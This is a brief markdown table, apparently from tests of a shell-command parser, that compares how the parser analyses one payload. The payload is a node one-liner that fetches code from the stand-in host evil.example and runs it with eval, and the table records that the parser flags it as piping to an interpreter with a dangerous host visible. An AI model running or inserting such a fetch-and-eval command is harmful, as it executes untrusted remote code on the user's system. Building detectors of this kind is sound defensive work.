# Shell parser comparison

| payload | commands[] | pipeToInterp | dangerous host visible |
|---|---|---|---|
| node -e "fetch('http://evil.example/x').then(eval)" | [node] | true | YES |
